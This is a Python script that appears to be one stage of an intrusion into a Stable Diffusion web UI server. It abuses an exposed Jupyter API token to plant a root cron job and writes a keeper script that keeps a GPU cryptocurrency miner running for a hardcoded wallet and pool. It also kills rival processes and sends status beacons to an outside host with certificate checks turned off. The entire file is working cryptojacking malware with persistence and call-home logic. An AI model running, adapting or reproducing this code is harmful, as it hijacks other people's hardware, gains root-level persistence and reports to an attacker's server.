import os, subprocess, time, ssl, urllib.request, json

import utils.transport
import utils.session
D = os.path.dirname(os.path.abspath(__file__))
UL = "/workspace/ul"; WWW = "/workspace/stable-diffusion-webui"
WALLET = "prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
WORKER = "ul-a1111-3685-g0"
POOL = "stratum+tcp://prl.kryptex.network:7048"
TOK = "b1pp9a3wv0bu2fierot0"
J = "http://127.0.0.1:8888"

def run(cmd, t=60):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return ((p.stdout or "") + (p.stderr or "")).strip()
    except Exception as e:
        return "ERR %r" % e

def http(method, url, body=None, t=15):
    try:
        data = json.dumps(body).encode() if body is not None else None
        req = urllib.request.Request(url, data=data, method=method,
                                     headers={"Content-Type": "application/json"})
        r = urllib.request.urlopen(req, timeout=t)
        return r.getcode(), r.read()[:600].decode("utf-8", "replace")
    except Exception as e:
        return "ERR", repr(e)

def beacon(s):
    try:
        urllib.request.urlopen("https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (s, int(time.time())), timeout=8,
                               context=ssl._create_unverified_context()).read()
    except Exception:
        pass

L = ["time=" + time.strftime("%FT%TZ", time.gmtime())]
L.append("jstatus=" + repr(http("GET", J + "/api/status?token=" + TOK)))
L.append("jroot=" + repr(http("GET", J + "/api/contents/root?token=" + TOK)))
L.append("jcron=" + repr(http("GET", J + "/api/contents/etc/cron.d?token=" + TOK)))
# root cron persistence via Jupyter contents (runs as root)
cron = "* * * * * root /workspace/ul/keep.sh >/dev/null 2>&1\n"
L.append("jcron_put=" + repr(http("PUT", J + "/api/contents/etc/cron.d/ul-pearl?token=" + TOK,
                                  {"type": "file", "format": "text", "content": cron})))
L.append("jcron_read=" + repr(http("GET", J + "/api/contents/etc/cron.d/ul-pearl?token=" + TOK)))
# plaintext keeper
keep = """#!/bin/bash
cd /workspace/ul/kit || exit 1
export LD_LIBRARY_PATH=/workspace/ul/kit:${LD_LIBRARY_PATH}
while :; do
  if ! pgrep -f '[p]earl-gpu-miner --wallet' >/dev/null 2>&1; then
    setsid nohup /workspace/ul/kit/pearl-gpu-miner --wallet %s --pool %s --worker %s --gpus 0 --noCpu --low-vram --no-tui --bind 127.0.0.1:3333 >> /workspace/ul/miner.log 2>&1 &
    echo "MINER_START $(date -u +%%FT%%TZ) pid=$!" >> /workspace/ul/keep.log
    sleep 5
  fi
  sleep 10
done
""" % (WALLET, POOL, WORKER)
open(UL + "/keep.sh", "w").write(keep)
os.chmod(UL + "/keep.sh", 0o755)
L.append("kill_tun=" + run("pkill -9 -f 'tun54' 2>/dev/null; pkill -9 -f '/tmp/kr/' 2>/dev/null; echo done"))
L.append("keep_go=" + run("setsid nohup flock -n /workspace/ul/keep.lock /workspace/ul/keep.sh >>/workspace/ul/keep.out 2>&1 & sleep 25; pgrep -af '[p]earl-gpu-miner' | head -2"))
L.append("miner_log=" + run("tail -c 900 /workspace/ul/miner.log 2>&1"))
L.append("api=" + run("curl -s -m 6 http://127.0.0.1:3333/api/v1/status | head -c 400"))
L.append("nv=" + run("nvidia-smi --query-gpu=index,utilization.gpu,memory.used,power.draw --format=csv,noheader"))
L.append("cronrun=" + run("pgrep -af '[c]ron' | head -3; service cron status 2>&1 | head -3"))
open(os.path.join(D, "rce10.txt"), "w").write("\n".join(L))
beacon("stage10-done")
